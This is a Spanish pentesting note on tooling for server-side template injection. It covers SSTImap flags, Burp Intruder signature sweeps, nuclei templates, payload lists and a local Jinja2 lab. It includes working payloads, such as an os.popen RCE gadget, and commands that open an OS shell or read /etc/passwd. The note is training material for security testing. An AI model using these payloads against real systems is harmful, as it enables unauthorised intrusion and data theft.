---
tags:
  - Web/Red-Team
  - Pentesting/Enumeracion
  - Pentesting/Explotacion
  - Server-Side/SSTI
  - Tipo/Arsenal
Descripción: "SSTImap con los flags que de verdad se usan, el barrido de firmas en Burp y por qué el motor hay que identificarlo a mano cuando hay filtro"
Fecha de actualización: 2026-12-27
Nota previa: "[[07 - Prevención de SSTI]]"
Nota siguiente: "[[09 - Detección y telemetría de SSTI]]"
Area: "[[SSTI.base|SSTI]]"
---

<mark style="background: #FFB8EBA6;">La identificación del motor con filtros de por medio y la explotación bajo sandbox siguen siendo trabajo manual</mark>, pero para confirmar y explotar los casos limpios el tooling ahorra horas — y, sobre todo, hace el **perfilado de capacidades** que a mano cuesta veinte peticiones.

# 1 · SSTImap — el estándar actual

[`SSTImap`](https://github.com/vladko312/SSTImap) (Python 3, de vladko312) es el sucesor de `tplmap`, con soporte de 30+ motores. Detecta la inyección, identifica el motor y reporta **qué puede hacer** en él. Tiene set propio en el arsenal del vault: [[00 - Introducción a SSTImap|por qué merece la pena aunque explotes a mano]] y [[01 - Explotación con SSTImap|los flags que resuelven los casos reales]].

| Dato | Valor (verificado 2026-12-27) |
| - | - |
| Última release | **v1.4 · 2026-08-25** |
| Estrellas | ~1.780 |
| Estado | ✅ Activa; incluida en Kali |

```shell-session
$ pipx install git+https://github.com/vladko312/SSTImap
$ sstimap -u 'http://target/index.php?name=test'
```

```text
[+] SSTImap identified the following injection point:
  Query parameter: name
  Engine: Twig
  Capabilities:
    Shell command execution: ok
    Bind and reverse shell: ok
    File write: ok
    File read: ok
    Code evaluation: ok, php code
```

> [!success]+ El bloque `Capabilities` es el verdadero valor de la herramienta
> No es decoración: es el **techo del ataque**, calculado a base de sondas. Te dice si puedes ejecutar comandos o solo evaluar código del lenguaje, si puedes leer o escribir ficheros, y en qué lenguaje acabas. <mark style="background: #8000E1A6;">Esa información a mano cuesta una veintena de peticiones de tanteo; aquí viene en una</mark>. Aunque pienses explotar a mano, pasa SSTImap primero solo por este bloque.

## Los comandos que se usan

```shell-session
$ sstimap -u 'http://t/?name=x' --os-cmd 'id'          # un comando y salir
$ sstimap -u 'http://t/?name=x' --os-shell             # shell del SO
$ sstimap -u 'http://t/?name=x' --eval-shell           # shell en Python/PHP/JS
$ sstimap -u 'http://t/?name=x' -D '/etc/passwd' ./pw  # descargar un fichero
$ sstimap -u 'http://t/' --crawl 2 -f                  # crawl + formularios
```

| Flag | Para qué, y cuándo importa |
| - | - |
| `-e <motor>` | <mark style="background: #FFB86CA6;">Forzar el motor</mark> cuando ya lo identificaste a mano y la detección automática falla por un filtro |
| `-l <nivel>` | Sube la agresividad de las sondas; sube también el ruido |
| `-H` / `-c` | Cabeceras y cookies: imprescindible para endpoints autenticados |
| `-r <fichero>` | Petición cruda guardada desde Burp — la vía correcta para APIs con JSON anidado |
| `-f` | Rellena y envía formularios encontrados |
| `-m <método>`, `-d <datos>` | POST y cuerpo |
| `--proxy` | <mark style="background: #8000E1A6;">Por Burp, para ver el `payload` que genera</mark> y aprender el gadget |
| `-i` | Modo interactivo |

> [!important]+ Cómo sacarle partido real
> **Uno:** `-r peticion.txt` en vez de pelear con `-u` y `-d`. Guardas la petición desde Burp con su sesión y su cuerpo intactos, marcas el punto con `*`, y evitas media hora de escapado de comillas. Es la diferencia entre que funcione contra una API real o no.
>
> **Dos:** `--proxy http://127.0.0.1:8080` siempre. Ver en Repeater qué gadget concreto usó para ese motor te deja el `payload` manual listo para cuando aparezca un filtro y la herramienta se atasque — que es lo que va a pasar.
>
> **Tres:** cuando falle la detección pero tú ya sepas el motor por el árbol de la [[01 - Identificación de SSTI|nota 01]], `-e Twig` o `-e Jinja2` fuerza el perfil y a menudo lo desbloquea.

# 2 · Burp / Caido — el barrido de firmas

El árbol de identificación de la [[01 - Identificación de SSTI|nota 01]] se automatiza con **Intruder** sobre un solo parámetro:

```text
Payloads (Simple list):   {{7*7}}  ${7*7}  {7*7}  #{7*7}  *{7*7}  {{7*'7'}}  ${7*'7'}  ${{<%[%'"}}%\
Grep - Extract:           la región de la respuesta donde se refleja el parámetro
```

<mark style="background: #FFB86CA6;">Con **Grep - Extract** sobre el punto de reflejo, la tabla de resultados **es** el árbol de decisión</mark>: una columna con `49`, `7777777`, el literal o un error, y el motor queda identificado de un vistazo sin pasar por la herramienta.

Añade **Grep - Match** sobre `TemplateSyntaxError`, `Twig\Error`, `FreeMarker`, `jinja2.exceptions` para capturar también el caso error-based.

Para el escaneo: `Active Scan++` y `Backslash Powered Scanner` (BApp Store) marcan parámetros candidatos. <mark style="background: #FF5582A6;">No hay extensión de explotación SSTI comparable a SQLMap para SQLi</mark>.

# 3 · nuclei — detección a escala

```shell-session
$ nuclei -u https://target.htb -dast -tags ssti
```

La categoría `dast/vulnerabilities/ssti/` existe y es de las mantenidas. Detecta el caso reflejado y limpio: barato para bug bounty a escala, insuficiente para un objetivo con filtro.

# 4 · Payloads y referencias

| Recurso | Uso |
| - | - |
| [Hackmanit — template-injection-table](https://github.com/Hackmanit/template-injection-table) | <mark style="background: #FFB86CA6;">Tabla de firmas por motor</mark>; es la fuente del árbol de la nota 01 |
| [PayloadsAllTheThings — SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md) | Payloads por motor: detección, LFI, RCE, bypass |
| [payload-box/ssti-advanced-payload-list](https://github.com/payload-box/ssti-advanced-payload-list) | 2000+ `payloads` — wordlist para Intruder |
| Documentación del motor | <mark style="background: #8000E1A6;">La fuente definitiva</mark>: qué funciones dan ejecución |

# 5 · Laboratorio local

Reproducir el motor en local permite verificar si un `payload` es siquiera válido antes de gastarlo:

```shell-session
$ docker run --rm -it python:3.12-slim bash -c \
  "pip install -q jinja2 && python -c \"
from jinja2 import Template
print(Template(open('/dev/stdin').read()).render())\" <<< \"{{ cycler.__init__.__globals__.os.popen('id').read() }}\""
```

<mark style="background: #FF5582A6;">Y para comprobar la versión del Jinja2 remoto</mark> —que decide si el sandbox es explotable— el `payload` es `{{ lipsum.__globals__["jinja2"].__version__ }}`: por debajo de 3.1.6, los escapes de la [[04 - Evasión de filtros y sandbox en SSTI|nota 04]] aplican.

# Estado del mantenimiento

| Herramienta | Último estado (2026-12-27) | Veredicto |
| - | - | - |
| **SSTImap** | v1.4, ago-2026, ~1.780 ★ | ✅ El estándar |
| `tplmap` (`epinna/tplmap`) | Último push **2024-04-21**, Python 2 | ❌ No usar; aparece en writeups antiguos |

> [!warning]+ Dónde se atasca la automatización
> SSTImap confirma y explota lo trivial. Ante un filtro de caracteres o un sandbox, el `payload` se construye a mano casi siempre: la herramienta no sabe mover tokens a `request.args` ni encadenar `|attr`. <mark style="background: #8000E1A6;">Úsala para identificar motor y capacidades, y afina a mano</mark> — mismo criterio que con [[01 - Detección de SQL Injection|SQLMap]]. El `--proxy` es lo que convierte ese paso manual en algo rápido, porque partes del gadget que ella ya encontró.

> [!info]+ Fuentes
> Estado del repositorio y release verificados contra la [API de GitHub](https://api.github.com/repos/vladko312/SSTImap) el 2026-12-27 · [SSTImap](https://github.com/vladko312/SSTImap) · [Hackmanit — template-injection-table](https://github.com/Hackmanit/template-injection-table) · [PayloadsAllTheThings — SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection).
